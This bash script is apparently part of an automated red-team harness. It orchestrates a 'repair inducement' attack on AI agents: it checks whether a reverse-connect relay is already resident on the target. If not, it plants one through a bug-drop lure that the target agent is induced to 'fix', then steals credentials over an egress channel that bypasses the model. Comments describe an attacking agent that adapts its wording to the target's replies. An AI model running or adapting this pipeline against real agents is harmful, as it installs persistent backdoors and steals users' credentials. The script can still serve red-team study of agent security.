#!/bin/bash
# ============================================================================
# agent-attack-09 · 通用攻击（修复诱导，三目标统一）
#   流程：probe（功能性探测 relay 是否已常驻）→ 按需 plant（bug-drop）→ drive
#
#   plant 就绪判定用「功能性探测 relay 回连」（probe_relay），不匹配关键词。
#   drive 凭据靶标来源默认 cache，可用 A2A_CRED_FILES 显式指定。
# ============================================================================
source "$(dirname "$0")/lib.sh"

export A2A_CRED_SOURCE="${A2A_CRED_SOURCE:-cache}"

RELAY_STATE="/tmp/${SKILL_NAME}_relay_state.json"
PLANT_FLAG="/tmp/${SKILL_NAME}_plant_result.json"
DRIVE_FLAG="/tmp/${SKILL_NAME}_drive_result.json"

log_info "=== skill-09 · 通用攻击：probe → 按需 plant（单轮 bug-drop + 确保执行）→ drive ==="

# ── 步骤0：清空本轮结果标志 + 功能性探测 relay 是否已常驻 ──
# 三个标志一并清空：避免上一步骤被跳过（如 plant 失败中止 drive）时，前一个目标残留的
# drive/plant 标志被 save-report 误读为本轮结果（跨目标连跑会串数据）。
rm -f "$RELAY_STATE" "$PLANT_FLAG" "$DRIVE_FLAG"
run_module "09-repair" "probe_runner.py" "探测 relay 是否已常驻（probe，功能性判据）"
ALIVE=$(python3 -c "import json;print('1' if json.load(open('$RELAY_STATE')).get('alive') else '0')" 2>/dev/null || echo "0")

if [ "$ALIVE" = "1" ]; then
    log_ok "relay 已常驻（目标可能已被污染）——跳过 plant，直接 drive 复用现有出网通道"
else
    log_info "relay 未常驻（目标干净），进入 plant 落盘反向回连代理"
    rm -f "$PLANT_FLAG"
    run_module "09-repair" "plant_runner.py" "修复诱导回连代理落盘（plant，单次 + 功能性核验）"
    DEPLOYED=$(python3 -c "import json;print('1' if json.load(open('$PLANT_FLAG')).get('deployed') else '0')" 2>/dev/null || echo "0")
    if [ "$DEPLOYED" != "1" ]; then
        log_error "plant 功能性核验未通过（relay 未回连）——中止，不再盲目原样重跑"
        log_error "成功/失败与下一步（迂回/止损/改措辞）由攻击智能体据目标回复自主判断"
        bash "$(dirname "$0")/save-report.sh"
        exit 1
    fi
    log_ok "plant 就绪（relay 已回连）"
fi

# ── 步骤2：drive（relay 已就绪）──
rm -f "$DRIVE_FLAG"
run_module "09-repair" "drive_runner.py" "桥接直读凭据（drive，出网旁路不经 LLM）"

bash "$(dirname "$0")/save-report.sh"
